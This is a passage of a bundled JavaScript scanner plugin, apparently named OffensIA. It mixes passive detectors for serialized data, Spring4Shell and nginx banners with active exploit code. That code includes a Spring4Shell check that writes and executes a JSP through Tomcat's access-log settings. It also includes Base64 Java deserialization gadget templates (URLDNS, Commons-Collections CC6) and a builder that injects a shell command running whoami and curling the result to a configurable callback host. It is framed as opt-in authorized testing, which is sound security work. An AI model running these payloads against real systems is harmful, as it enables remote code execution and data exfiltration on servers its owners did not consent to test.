  if (raw && raw.length >= 5 && raw[0] === 172 && raw[1] === 237 && raw[2] === 0 && raw[3] === 5 && [112, 115, 116, 117, 118, 124, 126].includes(raw[4] ?? -1)) {
    found.push({ format: "Java Object Serialization", section, evidence: "AC ED 00 05" });
  }
  if (raw && raw.length >= 2 && raw[0] === 128 && [2, 3, 4, 5].includes(raw[1] ?? -1)) {
    found.push({ format: "Python pickle", section, evidence: `80 ${raw[1]?.toString(16).padStart(2, "0")}` });
  }
  if (raw && raw.length >= 2 && raw[0] === 4 && raw[1] === 8) {
    found.push({ format: "Ruby Marshal", section, evidence: "04 08" });
  }
  const sample = text.slice(0, 1e6);
  let decodedSample = sample;
  if (sample.includes("%")) {
    try {
      decodedSample = decodeURIComponent(sample);
    } catch {
    }
  }
  const javaBase64 = /\brO0AB[A-Za-z0-9+/_-]{8,}={0,2}/g;
  let javaStreamFound = false;
  let candidate;
  let examined = 0;
  while ((candidate = javaBase64.exec(decodedSample)) !== null && examined++ < 32) {
    if (decodedJavaStream(candidate[0])) {
      javaStreamFound = true;
      break;
    }
  }
  if (javaStreamFound) {
    found.push({ format: "Java Object Serialization (Base64)", section, evidence: "rO0AB\u2026" });
  }
  if (/\baced0005(?:70|73|74|75|76|7c|7e)[0-9a-f]*\b/i.test(decodedSample)) {
    found.push({ format: "Java Object Serialization (hex)", section, evidence: "aced0005\u2026" });
  }
  if (/\bO:\d+:"[^"\r\n]{1,100}":\d+:\{/.test(sample)) {
    found.push({ format: "PHP serialized object", section, evidence: "O:<length>:<class>:<properties>" });
  }
  if (/\bAAEAAAD[A-Za-z0-9+/]{12,}={0,2}\b/.test(sample)) {
    found.push({ format: ".NET BinaryFormatter candidate (Base64)", section, evidence: "AAEAAAD\u2026" });
  }
  return found;
}
var serialized_data_marker_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const { request, response } = context.target;
    const requestBody = request.getBody();
    const responseBody = response?.getBody();
    const candidates = [
      ...detectSerializedData(requestBody?.toRaw(), requestBody?.toText() ?? "", "request body"),
      ...detectSerializedData(responseBody?.toRaw(), responseBody?.toText() ?? "", "response body"),
      ...detectSerializedData(void 0, request.getQuery(), "request query"),
      ...detectSerializedData(void 0, (request.getHeader("Cookie") ?? []).join("; "), "Cookie header"),
      ...detectSerializedData(void 0, (response?.getHeader("Set-Cookie") ?? []).join("; "), "Set-Cookie header")
    ];
    const seen = /* @__PURE__ */ new Set();
    const findings = candidates.filter((marker) => {
      const key = `${marker.format}:${marker.section}`;
      if (seen.has(key)) return false;
      seen.add(key);
      return true;
    }).slice(0, 6).map((marker) => ({
      name: `Serialized data marker: ${marker.format}`,
      description: `A ${marker.format} signature was observed in the ${marker.section}. Signature: \`${marker.evidence}\`. This indicates serialized data, not insecure deserialization. Confirm that attacker-controlled input reaches a deserializer before assessing exploitability.`,
      severity: Severity.INFO,
      correlation: { requestID: request.getId(), locations: [] }
    }));
    return done({ state, findings });
  });
  return {
    metadata: {
      id: "serialized-data-marker",
      name: "Serialized Data Marker",
      description: "Passive signatures for Java, PHP, Python, Ruby and .NET serialized data in HTTP messages; no payload mutation",
      type: "passive",
      tags: [Tags.DESERIALIZATION, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    initState: () => ({})
  };
});

// CVE-2022-22965 affects Spring data binding of query/form fields, not JSON
// @RequestBody. A matching field is an attempt/candidate, never proof of RCE.
function spring4ShellObservedFields(request) {
  const fields = [];
  const add = (name, source) => {
    let normalized = String(name).toLowerCase();
    try { normalized = decodeURIComponent(normalized); } catch { /* Keep the already decoded form. */ }
    if (/^class\.module\.classloader(?:\.|$)/.test(normalized)) {
      fields.push({ source, valve: /^class\.module\.classloader\.resources\.context\.parent\.pipeline\.first\.(?:pattern|suffix|directory|prefix|filedateformat)$/.test(normalized) });
    }
  };
  for (const name of new URLSearchParams((request.getQuery?.() ?? "").replace(/^\?/, "")).keys()) add(name, "query");
  const contentType = (request.getHeader?.("content-type") ?? []).join(";").toLowerCase();
  const body = (request.getBody?.()?.toText?.() ?? "").slice(0, 65536);
  if (contentType.includes("application/x-www-form-urlencoded")) {
    for (const name of new URLSearchParams(body).keys()) add(name, "form body");
  } else if (contentType.includes("multipart/form-data")) {
    for (const match of body.matchAll(/\bname="([^"]{1,512})"/gi)) add(match[1], "multipart form");
  }
  return fields;
}
var spring4shell_passive_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const fields = spring4ShellObservedFields(context.target.request);
    if (fields.length === 0) return done({ state });
    const valve = fields.some((field) => field.valve);
    const sources = [...new Set(fields.map((field) => field.source))].join(" and ");
    return done({ state, findings: [{
      name: valve ? "Spring4Shell AccessLogValve exploit path observed" : "Spring4Shell classloader binding path observed",
      description: `CVE-2022-22965 candidate: a ${sources} parameter reaches \`class.module.classLoader\`${valve ? " and the Tomcat AccessLogValve property chain" : ""}. This is an observed request pattern, not proof that the endpoint binds the field or that the server is vulnerable. Spring's reported exploit also requires a vulnerable framework version, JDK 9+, and a compatible WAR/container deployment. Use the separately selected JSP proof check only with authorization for a server-side file write. No parameter values are copied into this finding.`,
      severity: Severity.INFO,
      validationStatus: "suspected",
      correlation: { requestID: context.target.request.getId(), locations: [] }
    }] });
  });
  return {
    metadata: {
      id: "spring4shell-passive",
      name: "Spring4Shell Passive Watch",
      description: "Observes CVE-2022-22965 data-binding parameter paths in query and form traffic; candidate only, no requests sent",
      type: "passive",
      tags: [Tags.FRAMEWORK, Tags.RCE, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// Adapted from the Java4Shell and nginx2root fingerprint checks proposed in
// PR #3. An HTTP fingerprint cannot reveal the JVM build/CPU or nginx patches.
function java4ShellSurface(request) {
  const auth = (request.getHeader?.("authorization") ?? []).join(" ");
  if (/^Basic\s+[A-Za-z0-9+/_=-]+$/i.test(auth)) return "HTTP Basic credentials";
  const inspect = (encoded) => {
    for (const [name, value] of new URLSearchParams(encoded)) {
      if (/^(?:SAMLRequest|SAMLResponse|assertion|base64(?:data|input)?|encoded(?:data|input)?)$/i.test(name) && /^[A-Za-z0-9+/_=-]{8,}$/.test(value)) {
        return `parameter ${name}`;
      }
    }
    return "";
  };
  const query = inspect(request.getQuery?.() ?? "");
  if (query) return query;
  const type = (request.getHeader?.("content-type") ?? []).join(" ");
  if (/application\/x-www-form-urlencoded/i.test(type)) {
    return inspect((request.getBody?.()?.toText?.() ?? "").slice(0, 65536));
  }
  return "";
}
function java4ShellStackSignal(request, response) {
  const server = (response?.getHeader?.("server") ?? []).join(" ");
  const powered = (response?.getHeader?.("x-powered-by") ?? []).join(" ");
  const product = (response?.getHeader?.("x-jenkins") ?? []).join(" ");
  const cookie = (request.getHeader?.("cookie") ?? []).join(" ");
  const setCookie = (response?.getHeader?.("set-cookie") ?? []).join(" ");
  if (product || /apache-coyote|tomcat|jetty|wildfly|jboss|undertow/i.test(`${server} ${powered}`)) return "Java application server header";
  if (/\bJSESSIONID\s*=/i.test(`${cookie} ${setCookie}`)) return "JSESSIONID cookie";
  if (/\.(?:jsp|jsf|faces)(?:$|[/?])/i.test(request.getPath?.() ?? "")) return "Java servlet path";
  return "";
}
var java4shell_detection_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const request = context.target.request;
    const surface = java4ShellSurface(request);
    const stack = java4ShellStackSignal(request, context.target.response);
    if (!surface || !stack) return done({ state });
    return done({ state, findings: [{
      name: "Java4Shell (CVE-2026-114938) exposure to assess",
      description: `The intercepted request includes ${surface}, and ${stack} suggests a Java application. This is only a triage signal for CVE-2026-114938; the plugin did not send a malformed Base64 payload. HTTP cannot establish the exact OpenJDK build, CPU AVX-512 VBMI support, Base64 decoder path, or mitigation flags. Verify locally with the runtime vendor's advisory, Java build and CPU features. No credential or parameter value is stored in this finding.`,
      severity: Severity.INFO,
      validationStatus: "suspected",
      correlation: { requestID: request.getId(), locations: [] }
    }] });
  });
  return {
    metadata: {
      id: "java4shell-detection",
      name: "Java4Shell (CVE-2026-114938) Passive Triage",
      description: "Correlates a Java fingerprint with a Base64 input surface; information only, no overflow trigger",
      type: "passive",
      tags: [Tags.RCE, Tags.INFRASTRUCTURE, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

function compareNginxVersions(left, right) {
  const a = left.split(".").map(Number);
  const b = right.split(".").map(Number);
  for (let i = 0; i < 3; i += 1) {
    if (a[i] !== b[i]) return a[i] - b[i];
  }
  return 0;
}
var nginx2root_detection_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const server = (context.target.response?.getHeader?.("server") ?? []).join(" ");
    const match = /\bnginx\/(\d+\.\d+\.\d+)\b/i.exec(server);
    if (!match) return done({ state });
    const version = match[1];
    if (compareNginxVersions(version, "1.9.5") < 0 || compareNginxVersions(version, "1.31.9") >= 0 || /^1\.30\./.test(version) && compareNginxVersions(version, "1.30.7") >= 0) return done({ state });
    return done({ state, findings: [{
      name: `nginx2root (CVE-2026-123007) banner candidate`,
      description: `The Server header advertises nginx/${version}, within the upstream range for CVE-2026-123007. This is a banner-only possibility. Distribution backports, the actual binary, HTTP/2 configuration and exploitability are unknown; confirm on the host against the vendor advisory. No memory-corruption payload is sent.`,
      severity: Severity.INFO,
      validationStatus: "suspected",
      correlation: { requestID: context.target.request.getId(), locations: [] }
    }] });
  });
  return {
    metadata: {
      id: "nginx2root-detection",
      name: "nginx2root (CVE-2026-123007) Passive Triage",
      description: "Flags affected upstream nginx banner ranges; information only, no memory-corruption trigger",
      type: "passive",
      tags: [Tags.RCE, Tags.INFRASTRUCTURE, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

const SPRING4SHELL_VALVE = "class.module.classLoader.resources.context.parent.pipeline.first.";
function spring4ShellFormSpec(request, fields) {
  const spec = request.toSpec();
  const encoded = new URLSearchParams(Object.entries(fields).map(([name, value]) => [SPRING4SHELL_VALVE + name, value])).toString();
  if (/^(?:GET|HEAD)$/i.test(request.getMethod?.() ?? "")) {
    spec.setMethod("GET");
    const original = (request.getQuery?.() ?? "").replace(/^\?/, "");
    spec.setQuery(original ? `${original}&${encoded}` : encoded);
    spec.setBody("");
    return spec;
  }
  spec.setMethod("POST");
  spec.setHeader("Content-Type", "application/x-www-form-urlencoded");
  spec.setBody(encoded);
  return spec;
}
var spring4shell_jsp_proof_default = defineCheck(({ step }) => {
  step("prove", async (state, context) => {
    if (context.config?.allowSpring4ShellWriteProbe !== true) return done({ state });
    const source = context.target.request;
    const nonce = createPrefixedRandomId("").replace(/[^a-z0-9]/g, "");
    const filename = `offensia-s4s-${nonce}.jsp`;
    const marker = `OFFENSIA_S4S_PROOF:${nonce}`;
    const jspPath = `/${filename}`;
    const getSpec = (path) => {
      const spec = source.toSpec();
      spec.setMethod("GET");
      spec.setPath(path);
      spec.setQuery("");
      spec.setBody("");
      return spec;
    };
    // Never overwrite an existing resource, including a soft-404 returning 200.
    const preflight = await context.sdk.requests.send(getSpec(jspPath));
    if (preflight.response?.getCode() !== 404) return done({ state });
    let changed = false;
    try {
      const pattern = `%{X-OffensIA-S4S-Open}i out.print("${marker}"); new java.io.File(application.getRealPath(request.getServletPath())).delete(); %{X-OffensIA-S4S-Close}i`;
      changed = true;
      const setup = spring4ShellFormSpec(source, {
        pattern, suffix: ".jsp", directory: "webapps/ROOT", prefix: filename.slice(0, -4), fileDateFormat: ""
      });
      setup.setHeader("X-OffensIA-S4S-Open", "<%");
      setup.setHeader("X-OffensIA-S4S-Close", "%>//");
      await context.sdk.requests.send(setup);
      // Tomcat checks access-log rotation at most once per second. Wait for
      // the changed fileDateFormat to reopen the log at the JSP destination.
      await new Promise((resolve) => setTimeout(resolve, 1200));
      const trigger = getSpec(source.getPath());
      trigger.setHeader("X-OffensIA-S4S-Open", "<%");
      trigger.setHeader("X-OffensIA-S4S-Close", "%>//");
      await context.sdk.requests.send(trigger);
    } finally {
      if (changed) {
        // The remote original values cannot be read through this vulnerability.
        // Restore Tomcat's usual access-log settings on a best-effort basis.
        await context.sdk.requests.send(spring4ShellFormSpec(source, {
          pattern: "common", suffix: ".txt", directory: "logs", prefix: "localhost_access_log", fileDateFormat: ".yyyy-MM-dd"
        }));
      }
    }
    for (let attempt = 0; attempt < 5; attempt++) {
      if (attempt) await new Promise((resolve) => setTimeout(resolve, 1e3));
      const verified = await context.sdk.requests.send(getSpec(jspPath));
      const text = verified.response?.getBody?.()?.toText?.() ?? "";
      if (verified.response?.getCode() === 200 && text.includes(marker)) {
        return done({ state, findings: [{
          name: "Spring4Shell (CVE-2022-22965) JSP execution confirmed",
          description: `A unique marker was written through Tomcat AccessLogValve and returned by \`${jspPath}\` as an executed JSP. The JSP contains only a fixed marker print and a self-delete attempt; it accepts no commands. This proves the reported server-side file-write and JSP execution path. The check attempted to restore common Tomcat access-log settings, but cannot recover a custom original configuration. Verify log configuration and remove \`${jspPath}\` manually if it remains.`,
          severity: Severity.CRITICAL,
          validationStatus: "confirmed",
          correlation: { requestID: verified.request.getId(), locations: [] }
        }] });
      }
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "spring4shell-jsp-proof",
      name: "Spring4Shell JSP Proof (writes server file)",
      description: "Explicit opt-in only: changes Tomcat access-log settings, writes a marker-only JSP, checks execution, then attempts restore and self-delete",
      type: "active",
      tags: [Tags.FRAMEWORK, Tags.RCE],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 5, maxRequests: 6 }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/java-deser-watch/index.ts
var RICHFACES = /\/faces\/a4j_[0-9.]+\//i;
var JSF_FIELD = /\b(jsf_tree_64|jsf_state_64|javax\.faces\.ViewState)\b/i;
var JAVA_B64 = /\brO0AB[A-Za-z0-9+/=]{8,}/;
var JAVA_HEX = /\baced0005[0-9a-f]{8,}/i;
var VIEWSTATE_STATEFUL = /name="javax\.faces\.ViewState"[^>]*value="(?!stateless)[^"]+"/i;
var java_deser_watch_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const { request, response } = context.target;
    const url = request.getUrl();
    const reqBody = request.getBody()?.toText() ?? "";
    const respBody = response?.getBody()?.toText() ?? "";
    const haystack = `${url}
${reqBody}
${respBody}`;
    const findings = [];
    const add = (name, description, severity) => {
      findings.push({
        name,
        description,
        severity,
        correlation: { requestID: request.getId(), locations: [] }
      });
    };
    if (RICHFACES.test(url)) {
      add(
        "RichFaces resource \u2014 possible Java deserialization entry point",
        "The URL matches a RichFaces `/faces/a4j_<version>/` resource. These endpoints historically deserialize attacker-controlled state (CVE-2013-2165 / CVE-2018-14667). **Candidate, not confirmed** \u2014 verify the resource deserializes the `do`/`DATA` parameter.",
        Severity.MEDIUM
      );
    }
    if (JSF_FIELD.test(haystack) || VIEWSTATE_STATEFUL.test(respBody)) {
      add(
        "JSF serialized ViewState observed",
        "A JSF view-state field (`jsf_tree_64`/`jsf_state_64`/`javax.faces.ViewState`) is present. If the state is GZIP/Base64 and not encrypted/MAC'd, it may deserialize attacker input. **Candidate, not confirmed** \u2014 check that state is stateful and lacks integrity protection.",
        Severity.MEDIUM
      );
    }
    if (JAVA_B64.test(haystack) || JAVA_HEX.test(haystack)) {
      add(
        "Java serialized object stream disclosed",
        "A Java serialized stream magic marker (`AC ED 00 05`, base64 `rO0AB`) appears in the request or response. Serialized objects crossing a trust boundary are a deserialization risk. **Candidate, not confirmed** \u2014 confirm the sink deserializes untrusted input.",
        Severity.HIGH
      );
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "java-deser-watch",
      name: "Java Deserialization Watch (RichFaces / JSF / stream)",
      description: "Passively flags Java deserialization entry points: RichFaces resources, JSF view state, and Base64/magic-byte serialized streams",
      type: "passive",
      tags: [Tags.DESERIALIZATION, Tags.RCE, Tags.FRAMEWORK, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.HIGH, Severity.MEDIUM],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// A bounded follow-up for JSF candidates. This re-fetches the form page but
// never treats a state field or a differential HTTP status as proof of a sink.
var jsf_deser_active_triage_default = defineCheck(({ step }) => {
  step("inspect-form", async (state, context) => {
    const source = context.target.request;
    const text = `${source.getQuery?.() ?? ""}\n${source.getBody?.()?.toText?.() ?? ""}\n${source.getPath?.() ?? ""}`;
    if (!JSF_FIELD.test(text) && !RICHFACES.test(text)) return done({ state });
    const spec = source.toSpec();
    spec.setMethod("GET");
    spec.setBody("");
    spec.setQuery("");
    spec.removeHeader?.("Content-Type");
    spec.removeHeader?.("Content-Length");
    const referer = source.getHeader?.("Referer")?.[0];
    if (referer) {
      try {
        const page = new URL(referer, source.getUrl());
        if (page.origin === new URL(source.getUrl()).origin) {
          spec.setPath(page.pathname);
          spec.setQuery(page.search.slice(1));
        }
      } catch { /* Use the observed request path. */ }
    }
    const result = await context.sdk.requests.send(spec);
    const body = result.response?.getBody?.()?.toText?.() ?? "";
    const fieldSeen = JSF_FIELD.test(body) || VIEWSTATE_STATEFUL.test(body);
    if (!fieldSeen) return done({ state });
    return done({ state, findings: [{
      name: "JSF state field still exposed on form page",
      description: `A bounded GET to the same-origin form page returned HTTP ${result.response?.getCode?.() ?? "unknown"} and exposed a JSF state field. This confirms the field is still available, but does not prove unsafe deserialization, a gadget chain, DNS callback or command execution.`,
      severity: Severity.INFO,
      validationStatus: "informational",
      correlation: { requestID: source.getId(), locations: [] }
    }] });
  });
  return {
    metadata: {
      id: "jsf-deser-active-triage",
      name: "JSF State Active Triage",
      description: "Re-fetches one same-origin JSF form page to verify the state field is still exposed; no DNS or RCE payload",
      type: "active",
      tags: [Tags.DESERIALIZATION, Tags.FRAMEWORK],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 1 }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// The URLDNS and CC6 templates below are adapted from the user's FaceKiller
// plugin. They are inert until an explicitly selected active check runs.
const JSF_URLDNS_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IADGphdmEubmV0LlVSTJYlNzYa/ORyAwAHSQAIaGFzaENvZGVJAARwb3J0TAAJYXV0aG9yaXR5dAASTGphdmEvbGFuZy9TdHJpbmc7TAAEZmlsZXEAfgADTAAEaG9zdHEAfgADTAAIcHJvdG9jb2xxAH4AA0wAA3JlZnEAfgADeHD//////////3QAIXByb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHQAAHEAfgAFdAAEaHR0cHB4dAAoaHR0cDovL3Byb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHg=";
const JSF_CC6_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAAAI/QAAAAAAAAXNyADRvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMua2V5dmFsdWUuVGllZE1hcEVudHJ5iq3SmznBH9sCAAJMAANrZXl0ABJMamF2YS9sYW5nL09iamVjdDtMAANtYXB0AA9MamF2YS91dGlsL01hcDt4cHQAA2Zvb3NyACpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMubWFwLkxhenlNYXBu5ZSCnnkQlAMAAUwAB2ZhY3Rvcnl0ACxMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwc3IAOm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5DaGFpbmVkVHJhbnNmb3JtZXIwx5fsKHqXBAIAAVsADWlUcmFuc2Zvcm1lcnN0AC1bTG9yZy9hcGFjaGUvY29tbW9ucy9jb2xsZWN0aW9ucy9UcmFuc2Zvcm1lcjt4cHVyAC1bTG9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5UcmFuc2Zvcm1lcju9Virx2DQYmQIAAHhwAAAABXNyADtvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuQ29uc3RhbnRUcmFuc2Zvcm1lclh2kBFBArGUAgABTAAJaUNvbnN0YW50cQB+AAN4cHZyABFqYXZhLmxhbmcuUnVudGltZQAAAAAAAAAAAAAAeHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkludm9rZXJUcmFuc2Zvcm1lcofo/2t7fM44AgADWwAFaUFyZ3N0ABNbTGphdmEvbGFuZy9PYmplY3Q7TAALaU1ldGhvZE5hbWV0ABJMamF2YS9sYW5nL1N0cmluZztbAAtpUGFyYW1UeXBlc3QAEltMamF2YS9sYW5nL0NsYXNzO3hwdXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAAAnQACmdldFJ1bnRpbWV1cgASW0xqYXZhLmxhbmcuQ2xhc3M7qxbXrsvNWpkCAAB4cAAAAAB0AAlnZXRNZXRob2R1cQB+ABsAAAACdnIAEGphdmEubGFuZy5TdHJpbmeg8KQ4ejuzQgIAAHhwdnEAfgAbc3EAfgATdXEAfgAYAAAAAnB1cQB+ABgAAAAAdAAGaW52b2tldXEAfgAbAAAAAnZyABBqYXZhLmxhbmcuT2JqZWN0AAAAAAAAAAAAAAB4cHZxAH4AGHNxAH4AE3VyABNbTGphdmEubGFuZy5TdHJpbmc7rdJW5+kde0cCAAB4cAAAAAF0AF1zaCAtYyB1PSQod2hvYW1pKTtjdXJsJHtJRlN9LS1tYXgtdGltZSR7SUZTfTUke0lGU31odHRwOi8vJHUucmNlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZC90AARleGVjdXEAfgAbAAAAAXEAfgAgc3EAfgAPc3IAEWphdmEubGFuZy5JbnRlZ2VyEuKgpPeBhzgCAAFJAAV2YWx1ZXhyABBqYXZhLmxhbmcuTnVtYmVyhqyVHQuU4IsCAAB4cAAAAAFzcgARamF2YS51dGlsLkhhc2hNYXAFB9rBwxZg0QMAAkYACmxvYWRGYWN0b3JJAAl0aHJlc2hvbGR4cD9AAAAAAAAAdwgAAAAQAAAAAHh4eA==";
const JSF_TEMPLATE_HOST = "probe-placeholder.example.invalid";
const JSF_B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
function jsfB64Decode(input) {
  const clean = String(input).replace(/=+$/, "");
  const output = [];
  let bits = 0, value = 0;
  for (const char of clean) {
    const digit = JSF_B64.indexOf(char);
    if (digit < 0) throw new Error("Invalid template Base64");
    value = (value << 6) | digit;
    bits += 6;
    if (bits >= 8) { bits -= 8; output.push((value >>> bits) & 255); }
  }
  return Uint8Array.from(output);
}
function jsfB64Encode(bytes) {
  let output = "";
  for (let i = 0; i < bytes.length; i += 3) {
    const n = (bytes[i] << 16) | ((bytes[i + 1] ?? 0) << 8) | (bytes[i + 2] ?? 0);
    output += JSF_B64[(n >>> 18) & 63] + JSF_B64[(n >>> 12) & 63] + (i + 1 < bytes.length ? JSF_B64[(n >>> 6) & 63] : "=") + (i + 2 < bytes.length ? JSF_B64[n & 63] : "=");
  }
  return output;
}
function jsfAscii(value) { return Uint8Array.from([...value].map((char) => char.charCodeAt(0))); }
function jsfReplaceUtf(input, oldValue, nextValue) {
  const oldBytes = jsfAscii(oldValue), nextBytes = jsfAscii(nextValue);
  if (nextBytes.length > 65535) throw new Error("Replacement too long");
  let at = -1;
  outer: for (let i = 2; i <= input.length - oldBytes.length; i++) {
    if (input[i - 2] * 256 + input[i - 1] !== oldBytes.length) continue;
    for (let j = 0; j < oldBytes.length; j++) if (input[i + j] !== oldBytes[j]) continue outer;
    at = i; break;
  }
  if (at < 0) throw new Error("Serialized template field not found");
  const result = new Uint8Array(input.length - oldBytes.length + nextBytes.length);
  result.set(input.subarray(0, at - 2));
  result[at - 2] = nextBytes.length >>> 8; result[at - 1] = nextBytes.length & 255;
  result.set(nextBytes, at);
  result.set(input.subarray(at + oldBytes.length), at + nextBytes.length);
  return result;
}
function jsfCrc32(bytes) {
  let crc = -1;
  for (const byte of bytes) {
    crc ^= byte;
    for (let bit = 0; bit < 8; bit++) crc = crc >>> 1 ^ (crc & 1 ? 0xedb88320 : 0);
  }
  return (crc ^ -1) >>> 0;
}
function jsfGzipStored(bytes) {
  if (bytes.length > 65535) throw new Error("JSF proof is too large");
  const output = new Uint8Array(10 + 5 + bytes.length + 8);
  output.set([31, 139, 8, 0, 0, 0, 0, 0, 0, 3]);
  const at = 10, size = bytes.length, inverse = (~size) & 65535;
  output.set([1, size & 255, size >>> 8, inverse & 255, inverse >>> 8], at);
  output.set(bytes, at + 5);
  const crc = jsfCrc32(bytes), tail = at + 5 + size;
  for (let i = 0; i < 4; i++) { output[tail + i] = crc >>> (8 * i) & 255; output[tail + 4 + i] = size >>> (8 * i) & 255; }
  return output;
}
function jsfUrlDnsPayload(host) {
  if (!/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/.test(host) || host.length > 180) throw new Error("Invalid callback host");
  let stream = jsfB64Decode(JSF_URLDNS_TEMPLATE);
  stream = jsfReplaceUtf(stream, `http://${JSF_TEMPLATE_HOST}`, `http://${host}`);
  stream = jsfReplaceUtf(stream, JSF_TEMPLATE_HOST, host);
  return jsfB64Encode(jsfGzipStored(stream));
}
function jsfRcePayload(host) {
  if (!/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/.test(host) || host.length > 180) throw new Error("Invalid callback host");
  const original = "sh -c u=$(whoami);curl${IFS}--max-time${IFS}5${IFS}http://$u.rce-placeholder.example.invalid/";
  const command = `sh -c u=$(whoami);u=$(printf\${IFS}%s\${IFS}"$u"|tr\${IFS}-cd\${IFS}a-zA-Z0-9-|head\${IFS}-c\${IFS}40);test\${IFS}-n\${IFS}"$u"&&curl\${IFS}--max-time\${IFS}5\${IFS}http://${host}/;test\${IFS}-n\${IFS}"$u"&&curl\${IFS}--max-time\${IFS}5\${IFS}http://$u.${host}/`;
  const stream = jsfReplaceUtf(jsfB64Decode(JSF_CC6_TEMPLATE), original, command);
  return jsfB64Encode(jsfGzipStored(stream));
}
let oobDb;
async function getOobDb(sdk) {
  if (!oobDb) {
    const db = await sdk.meta.db();
    await db.exec("CREATE TABLE IF NOT EXISTS offensia_oob_config (id INTEGER PRIMARY KEY CHECK (id = 1), zone TEXT NOT NULL, api_url TEXT NOT NULL, api_key TEXT NOT NULL)");
    oobDb = db;
  }
  return oobDb;
}
async function readOobConfig(sdk) {
  const db = await getOobDb(sdk);
  return await (await db.prepare("SELECT zone, api_url, api_key FROM offensia_oob_config WHERE id = 1")).get();
}
function validateOobConfig(zoneInput, apiInput) {
  const zone = String(zoneInput ?? "").trim().toLowerCase().replace(/\.$/, "");
  if (!/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/.test(zone) || zone.length > 140) throw new Error("Informe um domínio DNS OOB válido");
  const apiTemplate = String(apiInput ?? "").trim();
  if (!apiTemplate || apiTemplate.length > 2048) throw new Error("Informe a URL da API de callbacks");
  const parsed = new URL(apiTemplate.replaceAll("{zone}", zone));
  if (parsed.protocol !== "https:" && !(parsed.protocol === "http:" && ["localhost", "127.0.0.1"].includes(parsed.hostname))) throw new Error("A API de callbacks exige HTTPS ou HTTP local");
  if (parsed.username || parsed.password || parsed.hash) throw new Error("A URL da API não pode conter credenciais ou fragmento");
  return { zone, apiTemplate, apiURL: parsed.href };
}
async function apiGetOobSettings(_sdk) {
  const row = await readOobConfig(getSDK());
  return { zone: row?.zone ?? "", apiURL: row?.api_url ?? "", hasApiKey: Boolean(row?.api_key) };
}
async function apiSaveOobSettings(_sdk, input) {
  if (!input || typeof input !== "object") throw new Error("Configuração OOB inválida");
  const { zone, apiTemplate } = validateOobConfig(input.zone, input.apiURL);
  const old = await readOobConfig(getSDK());
  if (input.apiKey != null && typeof input.apiKey !== "string") throw new Error("Credencial OOB inválida");
  if (input.apiKey?.length > 4096) throw new Error("Credencial OOB longa demais");
  const key = input.clearApiKey ? "" : input.apiKey ? input.apiKey : old?.api_key ?? "";
  const db = await getOobDb(getSDK());
  await (await db.prepare("INSERT INTO offensia_oob_config (id, zone, api_url, api_key) VALUES (1, ?, ?, ?) ON CONFLICT(id) DO UPDATE SET zone = excluded.zone, api_url = excluded.api_url, api_key = excluded.api_key")).run(zone, apiTemplate, key);
  return { zone, apiURL: apiTemplate, hasApiKey: Boolean(key) };
}
async function jsfOobSettings(sdk) {
  const row = await readOobConfig(sdk);
  if (!row) throw new Error("Configure o domínio OOB e a API de callbacks na aba Setup");
  const checked = validateOobConfig(row.zone, row.api_url);
  return { zone: checked.zone, apiURL: checked.apiURL, apiKey: row.api_key };
}
function jsfOobEvents(value) {
  const list = Array.isArray(value?.data) ? value.data : Array.isArray(value?.events) ? value.events : [];
  return list.filter((event) => event?.type === "dns" && typeof event.hostname === "string" && typeof event.created_at === "string");
}
function jsfEventTime(value) {
  const iso = value.replace(" ", "T");
